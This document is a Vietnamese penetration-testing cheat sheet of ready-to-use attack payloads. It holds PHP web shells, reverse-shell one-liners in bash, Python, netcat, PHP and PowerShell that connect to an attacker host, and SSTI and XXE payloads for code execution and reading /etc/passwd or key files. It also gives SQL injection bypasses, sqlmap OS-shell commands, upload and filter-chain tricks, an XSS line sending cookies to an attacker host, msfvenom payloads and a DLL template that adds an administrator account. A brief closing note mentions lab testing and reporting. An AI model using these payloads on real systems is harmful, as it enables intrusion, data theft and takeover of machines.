# 10. PAYLOADS & BYPASS NHANH

## 1. Web shell / reverse shell

### PHP

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_REQUEST['cmd']); ?>
<?php echo shell_exec(base64_decode($_GET['c'])); ?>
<?php $s=fsockopen("<LHOST>",<LPORT>);proc_open("/bin/bash",[$s,$s,$s],$p); ?>
```

### Reverse shell one-liner

```bash
# Bash
bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# Bash (URL encode khi truyền qua webshell)
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F<LHOST>%2F<LPORT>%200%3E%261%27

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# NC
nc -e /bin/bash <LHOST> <LPORT>
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> <LPORT> >/tmp/f

# PHP
php -r '$s=fsockopen("<LHOST>",<LPORT>);proc_open("/bin/bash",[$s,$s,$s],$p);'
```

### Listener

```bash
nc -lvnp <LPORT>
# hoặc
rlwrap nc -lvnp <LPORT>
```

Nâng cấp TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
Ctrl+Z
stty raw -echo; fg
stty rows 40 cols 160
```

### Non-alphanumeric PHP webshell (từ bài cũ)

Tham khảo: https://github.com/cli-ish/non-alphanumeric-webshell

```text
input=$_=[]..1;$_=${$_[6].$_[3].$_[4].$_[3].$_[3]^($_^$_[5]).+1625};$_[0]($_[1]);0=system&1=ls+-la
```

## 2. SSTI

### Jinja2 (Python/Flask)

```text
{{7*7}}
{{config}}
{{''.__class__.__mro__[1].__subclasses__()}}
```

RCE (từ bài cũ):

```text
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

Đọc file:

```text
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("cat /etc/passwd").read()}}{% endif %}{% endfor %}
```

### FreeMarker (Java)

```text
${"freemarker.template.utility.Execute"?new()("id")}
```

### Twig / Smarty

- Twig: `{{['id']|filter('system')}}` (tùy version), `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`.
- Smarty: `{php}system('id');{/php}` (cũ), `{system('id')}`.
- Tham khảo: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection

## 3. XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

Base64 (tránh lỗi ký tự đặc biệt):

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
```

Đọc JWT key:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/secrets/jwt.key">]>
<root><data>&xxe;</data></root>
```

OOB (nếu blind):

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://<KALI>/xxe.dtd">%xxe;]>
```

## 4. JWT

- Decode: https://jwt.io/ hoặc Python.
- Sửa payload `role: admin`; nếu biết key -> ký lại.
- `alg: none` (thử nếu server cấu hình sai).
- Weak key: crack bằng hashcat `-m 16500` hoặc `jwt_tool`.
- `jwt_tool` (repo `PoC/jwt_tool`):

```bash
python3 jwt_tool.py <JWT> -T
python3 jwt_tool.py <JWT> -C -d /usr/share/wordlists/rockyou.txt
```

- Key lấy từ XXE/LFI -> dùng Python `jwt.encode(payload, key, algorithm='HS256')`.

```python
import jwt
print(jwt.encode({"role":"admin","user":"admin"}, "moonlit-ribbon-signing-key-2026", algorithm="HS256"))
```

## 5. GraphQL

Introspection:

```json
{"query":"{__schema{types{name fields{name}}}}"}
```

Liệt kê mutation:

```json
{"query":"{__schema{mutationType{fields{name args{name type{name}}}}}}"}
```

Gọi mutation ẩn:

```json
{"query":"mutation { hiddenRoleSync(input: {username: \"user\"}) { role } }"}
```

## 6. SQLi

Login bypass:

```text
admin' -- -
admin' OR 1=1 -- -
admin' OR '1'='1' -- -
' OR 1=1 #
```

Union:

```text
' UNION SELECT 1,2,3-- -
' UNION SELECT username,password,3 FROM users-- -
```

Time-based:

```text
' OR SLEEP(5)-- -
'; WAITFOR DELAY '0:0:5'-- -
```

sqlmap:

```bash
sqlmap -r request.txt --batch --dbs
sqlmap -r request.txt --batch --dump -D <db> -T <table>
sqlmap -r request.txt --os-shell
sqlmap -r request.txt --file-read=/etc/passwd
```

## 7. File upload bypass

- Content-Type: `image/jpeg`, `image/png`, `image/gif`, `application/pdf`.
- Extension: `.php`, `.phtml`, `.php5`, `.phar`, `.php.jpg`, `.pjpg`, `.htaccess`.
- Magic bytes: `GIF89a;<?php ... ?>`.
- Double extension: `shell.php.jpg`.
- Null byte (cũ): `shell.php%00.jpg`.
- ZIP upload + zip-slip:

```python
import zipfile
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("../app/evil.dll", open("evil.dll", "rb").read())
```

## 8. LFI / PHP filter chain

```text
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/convert.base64-encode/resource=config.php
php://filter/convert.base64-encode/resource=../../wp-config.php
```

Filter chain RCE:

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
```

## 9. SSRF / Gopher

```text
http://127.0.0.1:PORT/
http://localhost:PORT/
file:///etc/passwd
gopher://127.0.0.1:6379/_...
```

Gopherus (repo `PoC/Gopherus`) cho Redis/MySQL/FastCGI:

```bash
python3 gopherus.py --exploit redis
```

## 10. XSS / CSRF (tham khảo)

```html
<script>fetch("http://<KALI>:8080/?c="+document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

CSRF form:

```html
<form name="a" action="http://<TARGET>/change-email" method="POST">
  <input name="email" value="a@b.com">
</form>
<script>document.a.submit()</script>
```

## 11. Reverse shell / payload Windows

```powershell
# PowerShell reverse shell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<LHOST>',<LPORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

```cmd
nc64.exe <LHOST> <LPORT> -e cmd.exe
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o evil.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o evil
```

## 12. DLL hijack C template

```c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
    }
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
```

Nếu cần export:

```def
LIBRARY evil
EXPORTS
    ServiceMain
```

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
```

## 13. Base64 nhanh

```bash
echo -n 'id' | base64
echo 'aWQ=' | base64 -d
# PowerShell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('whoami'))
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('d2hvYW1p'))
```

## 14. Mẹo encode URL

```bash
python3 -c "import urllib.parse; print(urllib.parse.quote('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'))"
```

## 15. Lưu ý

- Luôn kiểm tra payload trên môi trường lab trước khi dùng.
- Với web shell, thử `?cmd=id` và `?c=id` tùy biến thể.
- Nếu bị WAF: thử URL encode, double encode, đổi Content-Type, chunked, UTF-16LE (React2Shell), padding.
- Lưu request/response để đưa vào báo cáo.
